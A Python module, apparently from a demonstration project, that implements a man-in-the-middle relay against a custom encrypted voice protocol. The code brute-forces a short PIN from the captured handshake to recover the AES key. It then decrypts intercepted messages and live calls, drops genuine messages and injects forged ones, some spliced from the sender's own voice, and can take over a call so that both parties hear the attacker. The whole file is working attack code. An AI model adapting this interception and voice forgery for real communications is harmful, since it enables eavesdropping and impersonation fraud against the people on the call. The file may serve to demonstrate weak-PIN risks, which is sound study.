import json
import math
import os
import socket
import threading
import time
from collections import Counter
from typing import Callable, List, Optional

from . import analysis
from . import keys as K
from . import protocol as P

MODES = ("passive", "active")
TYPE_NAMES = {P.T_HELLO: "HELLO", P.T_AUTH: "AUTH", P.T_DATA: "DATA", P.T_BYE: "BYE"}
BURST_GAP = 1.0

DIR_OF = {"A->B": P.DIR_INITIATOR, "B->A": P.DIR_RESPONDER}


class Intercepted:
    def __init__(self, direction: str):
        self.direction = direction
        self.started = time.time()
        self.last = self.started
        self.data = bytearray()
        self.frames = 0
        self.frames_data = []

    def as_pcm(self) -> bytes:
        import numpy as np
        raw = bytes(self.data[: len(self.data) // 2 * 2])
        arr = (np.frombuffer(raw, dtype="<i2") // 4).astype("<i2")
        return arr.tobytes()

    def seconds(self, rate: int = 16000) -> float:
        return len(self.data) / 2 / rate

    def label(self) -> str:
        return (f"{time.strftime('%H:%M:%S', time.localtime(self.started))}  {self.direction}  "
                f"{self.frames} frames, {len(self.data)} B ≈ {self.seconds():.1f}s, "
                f"entropy {shannon_entropy(bytes(self.data[:200000])):.3f}")


def shannon_entropy(data: bytes) -> float:
    if not data:
        return 0.0
    n = len(data)
    return -sum(c / n * math.log2(c / n) for c in Counter(data).values())


class InspectionRelay:
    def __init__(self, listen_port: int, dest_host: str, dest_port: int,
                 mode: str = "passive",
                 capture_dir: Optional[str] = "captures",
                 on_log: Callable[[str], None] = print,
                 fake_pcm: Optional[bytes] = None, fake_rate: int = 16000,
                 pin_digits: int = 5, iterations: Optional[int] = None):
        if mode not in MODES:
            raise ValueError(f"mode must be one of {MODES}")
        self.listen_port, self.dest = listen_port, (dest_host, dest_port)
        self.mode = mode
        self.capture_dir, self.on_log = capture_dir, on_log
        self.fake_pcm, self.fake_rate = fake_pcm, fake_rate
        self.pin_digits = pin_digits
        self.iterations = K.PBKDF2_ITERATIONS if iterations is None else iterations
        self.stats = {"frames": 0, "bytes": 0, "data_frames": 0}
        self._srv: Optional[socket.socket] = None
        self._capture = None
        self._lock = threading.Lock()
        self.done = threading.Event()
        self.intercepted = []
        self._current = {}
        self._hs = {}
        self._cracked = False
        self._crack_failed = False
        self._forged = False
        self.source_transmitting = False
        self.injected = False
        self.detections = 0
        self.injections = 0
        self._src_sock = None
        self._dst_sock = None
        self._src_ip = None
        self._udp = None
        self._src_udp_addr = None
        self.on_udp_audio = lambda direction, pcm: None
        self._udp_audio = {}
        self._udp_started = {}
        # call packets that arrive before the key is cracked, kept as ciphertext so the
        # whole call can be decrypted once the user presses Decrypt
        self._udp_pending = []
        self._udp_lock = threading.Lock()
        self._crack_kicked = False
        self.call_active = False
        self._call_takeover = False
        self._takeover_to = "receiver"
        self._talk_seq = 10_000_000
        self._forge_dst = None
        self._forge_dir_byte = P.DIR_INITIATOR
        self._last_frame_time = {}
        self._sent_seq = {P.DIR_INITIATOR: -1, P.DIR_RESPONDER: -1}
        self._forge_msg_id = 0
        self._saved = set()
        self._inject_lock = threading.Lock()
        self._crack_lock = threading.Lock()
        self.cracked_pin: Optional[str] = None
        self.aes_key: Optional[bytes] = None
        self.recovered = []
        self.cracking = False
        self.crack_tries = 0
        self.crack_total = 10 ** pin_digits

    def _record(self, direction: str, seq: int, ct: bytes) -> None:
        now = time.time()
        with self._lock:
            cur = self._current.get(direction)
            if cur is None or now - cur.last > BURST_GAP:
                cur = Intercepted(direction)
                self._current[direction] = cur
                self.intercepted.append(cur)
            cur.data += ct
            cur.frames += 1
            cur.frames_data.append((seq, ct))
            cur.last = now

    def _capture_handshake(self, direction: str, ftype: int, payload: bytes) -> None:
        if ftype != P.T_HELLO:
            return
        try:
            d = json.loads(payload)
        except ValueError:
            return
        with self._lock:
            if direction == "A->B":
                self._hs["name_i"] = d.get("name", "")
                self._hs["nonce_i"] = bytes.fromhex(d.get("nonce", ""))
            else:
                self._hs["name_r"] = d.get("name", "")
                self._hs["nonce_r"] = bytes.fromhex(d.get("nonce", ""))
                if "proof" in d:
                    self._hs["proof_r"] = bytes.fromhex(d["proof"])

    def _handshake_ready(self) -> bool:
        return all(k in self._hs for k in
                   ("name_i", "nonce_i", "name_r", "nonce_r", "proof_r"))

    def _maybe_start_crack(self) -> None:
        if self.mode != "active" or not self._handshake_ready():
            return
        with self._lock:
            kick = not (self._crack_kicked or self._cracked or self._crack_failed)
            if kick:
                self._crack_kicked = True
        if kick:
            threading.Thread(target=self._ensure_cracked, daemon=True).start()

    def _ensure_cracked(self) -> Optional[bytes]:
        if self._cracked:
            return self.aes_key
        with self._crack_lock:
            if self._cracked:
                return self.aes_key
            return self._do_crack()

    def _do_crack(self) -> Optional[bytes]:
        if self._crack_failed or not self._handshake_ready():
            return None
        h = dict(self._hs)
        total = 10 ** self.pin_digits
        self.crack_total, self.crack_tries, self.cracking = total, 0, True
        self.on_log(f"[relay] captured the handshake; brute-forcing the "
                    f"{self.pin_digits}-digit PIN now ({total:,} keys)…")

        def prog(tries: int) -> None:
            self.crack_tries = tries
            if tries % max(total // 4, 1) == 0:
                self.on_log(f"[relay] brute force… {tries:,}/{total:,} ({tries * 100 // total}%)")

        r = analysis.brute_force_passphrase(
            h["name_i"], h["name_r"], h["nonce_i"], h["nonce_r"], h["proof_r"],
            role=b"R", iterations=self.iterations,
            candidates=analysis.pin_candidates(self.pin_digits),
            on_progress=prog, progress_every=max(total // 20, 1))
        self.cracking = False
        self.crack_tries = r["tries"]
        if not r["success"]:
            self._crack_failed = True
            self.on_log(f"[relay] brute force gave up after {r['tries']:,} guesses in "
                        f"{r['secs']:.1f}s - the passphrase is not a short PIN (safe).")
            return None
        self._cracked = True
        self.cracked_pin = r["passphrase"]
        self._install_key(r["aes_key"])
        self.on_log(f"[relay] *** CRACKED the PIN by brute force: '{r['passphrase']}' "
                    f"({r['tries']:,} guesses, {r['secs']:.1f}s) - AES-256 key recovered ***")
        return self.aes_key

    def senders_voice_fake(self, order=None):
        out = self.recover_all()
        if not out:
            return None
        direction, pcm, rate = out[-1]
        from . import analysis
        spliced = analysis.splice_voice(pcm, rate, order=order)
        return spliced, rate

    def inject_in_senders_voice(self, order=None) -> bool:
        res = self.senders_voice_fake(order=order)
        if not res:
            return False
        pcm, rate = res
        self.on_log("[relay] *** building a FAKE in the sender's own voice (spliced from the "
                    "decrypted real audio) ***")
        return self.inject_fake(pcm, rate)

    def inject_fake(self, pcm: bytes, rate: int = 16000) -> bool:
        with self._inject_lock:
            if not self.source_transmitting:
                return False
            key = self._ensure_cracked()
            with self._lock:
                dst, dir_byte = self._forge_dst, self._forge_dir_byte
            if not key or not dst or not pcm:
                return False
            self._emit_forged(dst, pcm, rate, dir_byte)
            self.injected = True
            self.injections += 1
            with self._lock:
                self.source_transmitting = False
                self._forged = False
                self._forge_dst = None
            return True

    def _emit_forged(self, dst: socket.socket, pcm: bytes, rate: int, dir_byte: int) -> None:
        from .peer import K_BEGIN, K_CHUNK, K_END, CHUNK
        from .crypto_layers import AESLayer
        import hashlib
        aes = AESLayer(self.aes_key)
        with self._lock:
            self._forge_msg_id += 1
            mid_val = self._forge_msg_id
            seq = self._sent_seq.get(dir_byte, -1) + 1
        start = seq

        def emit(pt: bytes):
            nonlocal seq
            ct = aes.encrypt(pt, P.data_nonce(dir_byte, seq), P.data_aad(dir_byte, seq))
            P.send_frame(dst, P.T_DATA, seq.to_bytes(8, "big") + ct)
            seq += 1

        meta = {"id": mid_val, "rate": rate, "channels": 1, "width": 2,
                "size": len(pcm), "sha256": hashlib.sha256(pcm).hexdigest()}
        emit(bytes([K_BEGIN]) + json.dumps(meta).encode())
        mid = mid_val.to_bytes(4, "big")
        for i in range(0, len(pcm), CHUNK):
            emit(bytes([K_CHUNK]) + mid + pcm[i:i + CHUNK])
        emit(bytes([K_END]) + mid)
        with self._lock:
            self._sent_seq[dir_byte] = seq - 1
        self.on_log(f"[relay] *** FORGED a fake voice message ({len(pcm)} bytes, "
                    f"{seq - start} frames, seq {start}..{seq - 1}) and sent it to the "
                    "receiver as the real sender ***")

    def _install_key(self, key: bytes) -> None:
        """Decrypt the call packets buffered before the crack, then publish the key so
        every later packet is decrypted live. Done under _udp_lock so none are lost."""
        from .crypto_layers import AESLayer
        aes = AESLayer(key)
        with self._udp_lock:
            for direction, label, data, t in self._udp_pending:
                seq = int.from_bytes(data[:8], "big")
                try:
                    pt = aes.decrypt(data[8:], P.udp_nonce(direction, seq), P.udp_aad(direction, seq))
                except Exception:
                    continue
                self._udp_audio.setdefault(label, bytearray()).extend(pt)
                self._udp_started.setdefault(label, t)
            n = len(self._udp_pending)
            self._udp_pending = []
            self.aes_key = key
        if n:
            self.on_log(f"[relay] decrypted {n} call packets captured before the crack")

    def recover_all(self, persist: bool = False) -> list:
        if not self._cracked and not self._handshake_ready():
            self.on_log("[relay] handshake not captured yet - wait for the peers to connect")
            return []
        key = self._ensure_cracked()
        if not key:
            return []
        has_udp = any(self._udp_audio.get(d) for d in self._udp_audio)
        if not self.intercepted and not has_udp:
            self.on_log("[relay] key recovered - nothing recorded yet; the live call now decrypts")
            self.recovered = []
            return []
        from .crypto_layers import AESLayer
        from .peer import K_BEGIN, K_CHUNK, K_END, K_STREAM
        aes = AESLayer(key)
        with self._lock:
            bursts = list(self.intercepted)
        by_dir = {}
        order = {}
        btime = {}
        idx = 0
        for m in bursts:
            dd = by_dir.setdefault(m.direction, {})
            for seq, ct in m.frames_data:
                dd[seq] = ct
                order[(m.direction, seq)] = idx
                btime[(m.direction, seq)] = m.started
                idx += 1
        items = []
        for direction, fmap in by_dir.items():
            dir_byte = DIR_OF.get(direction, P.DIR_INITIATOR)
            msg, meta, begin, begin_t = None, None, 0, 0.0
            call, call_begin, call_t = bytearray(), None, 0.0
            for seq in sorted(fmap):
                try:
                    pt = aes.decrypt(fmap[seq], P.data_nonce(dir_byte, seq),
                                     P.data_aad(dir_byte, seq))
                except Exception:
                    continue
                kind, body = pt[0], pt[1:]
                if kind == K_BEGIN:
                    msg, meta = bytearray(), json.loads(body)
                    begin = order.get((direction, seq), seq)
                    begin_t = btime.get((direction, seq), 0.0)
                elif kind == K_CHUNK and msg is not None:
                    msg += body[4:]
                elif kind == K_END and msg is not None:
                    rate = int(meta.get("rate", 16000)) if meta else 16000
                    items.append((begin_t, begin, direction, bytes(msg), rate))
                    msg, meta = None, None
                elif kind == K_STREAM:
                    if call_begin is None:
                        call_begin = order.get((direction, seq), seq)
                        call_t = btime.get((direction, seq), 0.0)
                    call += body
            if msg:
                rate = int(meta.get("rate", 16000)) if meta else 16000
                items.append((begin_t, begin, direction, bytes(msg), rate))
            if call:
                items.append((call_t, call_begin if call_begin is not None else 0,
                              direction, bytes(call), 16000))
        for direction, buf in self._udp_audio.items():
            if buf:
                items.append((self._udp_started.get(direction, 0.0), idx,
                              f"{direction} call", bytes(buf), 16000))
                idx += 1
        items.sort(key=lambda t: (t[0], t[1]))
        out = [(d, pcm, rate) for _, _, d, pcm, rate in items]
        # Only write WAVs to disk on an explicit request. recover_all runs on a
        # UI timer while a live call streams in, and the call buffer grows every
        # tick, so saving here would dump an ever-larger WAV many times a second
        # (its hash changes each time, defeating the dedup) and fill the disk.
        if persist and self.capture_dir and out:
            from .audio import save_wav
            import hashlib
            os.makedirs(self.capture_dir, exist_ok=True)
            for i, (direction, pcm, rate) in enumerate(out, 1):
                h = hashlib.sha256(pcm).hexdigest()
                if h not in self._saved:
                    self._saved.add(h)
                    path = os.path.join(self.capture_dir, time.strftime(f"recovered_%H%M%S_{i}.wav"))
                    save_wav(path, pcm, rate)
                    self.on_log(f"[relay] decrypted the REAL voice ({direction}) → {path} "
                                f"({len(pcm)} bytes, {len(pcm) / 2 / rate:.1f}s)")
        self.recovered = out
        return out

    def save_intercepted_wavs(self) -> None:
        if not self.capture_dir:
            return
        from .audio import save_wav
        for i, m in enumerate(self.intercepted, 1):
            path = os.path.join(self.capture_dir, time.strftime(
                f"intercepted_%H%M%S_{i}.wav", time.localtime(m.started)))
            save_wav(path, m.as_pcm())
            self.on_log(f"[relay] saved what the middle laptop hears (noise): {path}")

    def _start_udp_relay(self) -> None:
        try:
            u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            u.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            u.bind(("0.0.0.0", self.listen_port))
            u.settimeout(0.5)
        except OSError as e:
            self.on_log(f"[relay] UDP voice relay unavailable: {e}")
            return
        self._udp = u
        self.on_log(f"[relay] UDP voice relay on :{self.listen_port} (forwards and decrypts live calls)")
        threading.Thread(target=self._udp_relay_loop, daemon=True).start()

    def _udp_relay_loop(self) -> None:
        u = self._udp
        dst = self.dest
        while not self.done.is_set() and self._udp is not None:
            try:
                data, addr = u.recvfrom(65536)
            except socket.timeout:
                continue
            except OSError:
                break
            if not self.call_active:
                self.call_active = True
                self.on_log("[relay] *** a live CALL is in progress - relaying the UDP voice ***")
            # In active takeover the real sender<->receiver link is cut in BOTH
            # directions: neither one hears the other any more. The man in the middle
            # still decrypts both sides (to listen) and injects their own voice toward
            # the party chosen in set_call_takeover via inject_call_block.
            taking_over = self.mode == "active" and self._call_takeover
            if addr[0] == dst[0] and addr[1] == dst[1]:
                if self._src_udp_addr and not taking_over:
                    try:
                        u.sendto(data, self._src_udp_addr)
                    except OSError:
                        pass
                self._udp_decrypt(data, P.UDP_DIR_RESPONDER, "B->A")
            else:
                self._src_udp_addr = addr
                self._udp_decrypt(data, P.UDP_DIR_INITIATOR, "A->B")
                if not taking_over:
                    try:
                        u.sendto(data, dst)
                    except OSError:
                        pass

    def inject_call_block(self, block: bytes) -> bool:
        if not self.call_active or self._udp is None:
            return False
        key = self.aes_key
        if key is None:
            return False
        if self._takeover_to == "sender":
            dir_byte, target = P.UDP_DIR_RESPONDER, self._src_udp_addr
        else:
            dir_byte, target = P.UDP_DIR_INITIATOR, self.dest
        if not target:
            return False
        seq = self._talk_seq
        self._talk_seq += 1
        from .crypto_layers import AESLayer
        try:
            ct = AESLayer(key).encrypt(block, P.udp_nonce(dir_byte, seq),
                                       P.udp_aad(dir_byte, seq))
            self._udp.sendto(seq.to_bytes(8, "big") + ct, target)
        except OSError:
            return False
        return True

    def set_call_takeover(self, on: bool, to: str = "receiver") -> None:
        self._call_takeover = on
        if on:
            self._takeover_to = to
            if to == "sender":
                self.on_log("[relay] *** CALL TAKEOVER - talking to the SENDER as the receiver; "
                            "the sender now hears the man in the middle ***")
            else:
                self.on_log("[relay] *** CALL TAKEOVER - talking to the RECEIVER as the sender; "
                            "the receiver now hears the man in the middle ***")

    def _udp_decrypt(self, data: bytes, direction: int, label: str) -> None:
        if self.mode not in ("passive", "active") or len(data) < 8:
            return
        with self._udp_lock:
            key = self.aes_key
            if key is None and len(self._udp_pending) < 60_000:
                self._udp_pending.append((direction, label, bytes(data), time.time()))
        if key is None:
            # no key yet: the man in the middle hears only noise (the ciphertext as audio).
            # The key is recovered only when the user presses Decrypt - never automatically.
            try:
                self.on_udp_audio(label, self._noise_pcm(data[8:]))
            except Exception:
                pass
            return
        seq = int.from_bytes(data[:8], "big")
        from .crypto_layers import AESLayer
        try:
            pt = AESLayer(key).decrypt(data[8:], P.udp_nonce(direction, seq), P.udp_aad(direction, seq))
        except Exception:
            return
        self._udp_audio.setdefault(label, bytearray()).extend(pt)
        self._udp_started.setdefault(label, time.time())
        try:
            self.on_udp_audio(label, pt)
        except Exception:
            pass

    @staticmethod
    def _noise_pcm(ct: bytes) -> bytes:
        import numpy as np
        raw = bytes(ct[: len(ct) // 2 * 2])
        if not raw:
            return b""
        return (np.frombuffer(raw, dtype="<i2") // 4).astype("<i2").tobytes()

    def serve_once(self, ready: Optional[threading.Event] = None) -> None:
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(("0.0.0.0", self.listen_port))
        srv.listen(1)
        self._srv = srv
        self.listen_port = srv.getsockname()[1]
        self.on_log(f"[relay] listening on :{self.listen_port}, forwarding to "
                    f"{self.dest[0]}:{self.dest[1]} (mode={self.mode})")
        if ready:
            ready.set()
        a, addr = srv.accept()
        a.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        self._src_sock = a
        self._src_ip = addr[0]
        self.on_log(f"[relay] source connected from {addr[0]}")
        b = socket.create_connection(self.dest)
        b.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        self._dst_sock = b
        self.on_log("[relay] connected to destination")
        self._start_udp_relay()
        if self.capture_dir:
            os.makedirs(self.capture_dir, exist_ok=True)
            path = os.path.join(self.capture_dir, time.strftime("capture_%Y%m%d_%H%M%S.bin"))
            self._capture = open(path, "wb")
            self.on_log(f"[relay] saving captured ciphertext to {path}")
        t1 = threading.Thread(target=self._pump, args=(a, b, "A->B"), daemon=True)
        t2 = threading.Thread(target=self._pump, args=(b, a, "B->A"), daemon=True)
        t1.start(); t2.start()
        t1.join(); t2.join()
        u, self._udp = self._udp, None
        if u:
            try:
                u.close()
            except OSError:
                pass
        if self._capture:
            self._capture.close()
        srv.close()
        self.save_intercepted_wavs()
        self.on_log(f"[relay] finished: {self.stats}")
        self.done.set()

    def _pump(self, src: socket.socket, dst: socket.socket, label: str) -> None:
        buf = bytearray()
        data_count = 0
        try:
            while True:
                chunk = src.recv(65536)
                if not chunk:
                    break
                buf += chunk
                for ftype, payload, raw in P.parse_frames(buf):
                    out = [raw]
                    with self._lock:
                        self.stats["frames"] += 1
                        self.stats["bytes"] += len(raw)
                    name = TYPE_NAMES.get(ftype, str(ftype))
                    if ftype == P.T_DATA:
                        data_count += 1
                        with self._lock:
                            self.stats["data_frames"] += 1
                        seq = int.from_bytes(payload[:8], "big")
                        ct = payload[8:]
                        if self._capture:
                            self._capture.write(ct)
                        self._record(label, seq, ct)
                        if data_count <= 3 or data_count % 20 == 0:
                            self.on_log(f"[relay] {label} DATA seq={seq} {len(ct)}B "
                                        f"entropy={shannon_entropy(ct):.3f} bits/byte")
                        if self.mode == "active":
                            dir_byte = DIR_OF.get(label, P.DIR_INITIATOR)
                            now = time.time()
                            with self._lock:
                                last = self._last_frame_time.get(dir_byte, 0.0)
                                new_burst = now - last > BURST_GAP
                                self._last_frame_time[dir_byte] = now
                                if self.source_transmitting:
                                    action = "drop" if dir_byte == self._forge_dir_byte else "forward"
                                elif new_burst:
                                    action = "claim"
                                    self._forged = True
                                    self._forge_dst = dst
                                    self._forge_dir_byte = dir_byte
                                    self.detections += 1
                                    self.source_transmitting = True
                                elif dir_byte == self._forge_dir_byte:
                                    action = "drop"
                                else:
                                    action = "forward"
                                if action == "forward":
                                    self._sent_seq[dir_byte] = seq
                            if action == "claim":
                                out = []
                                self.on_log(f"[relay] *** {label} IS TRANSMITTING (message "
                                            f"#{self.detections}) - intercepting and dropping the real "
                                            "message; record a fake and inject it ***")
                                self._ensure_cracked()
                                if self.fake_pcm:
                                    self.inject_fake(self.fake_pcm, self.fake_rate)
                            elif action == "drop":
                                out = []
                    else:
                        self._capture_handshake(label, ftype, payload)
                        self.on_log(f"[relay] {label} {name} ({len(payload)}B)")
                    for r in out:
                        dst.sendall(r)
        except OSError:
            pass
        finally:
            for s in (src, dst):
                try:
                    s.shutdown(socket.SHUT_RDWR)
                except OSError:
                    pass

    def stop(self) -> None:
        for s in (self._src_sock, self._dst_sock):
            if s:
                try:
                    s.shutdown(socket.SHUT_RDWR)
                except OSError:
                    pass
        u, self._udp = self._udp, None
        for s in (self._srv, self._src_sock, self._dst_sock, u):
            if s:
                try:
                    s.close()
                except OSError:
                    pass
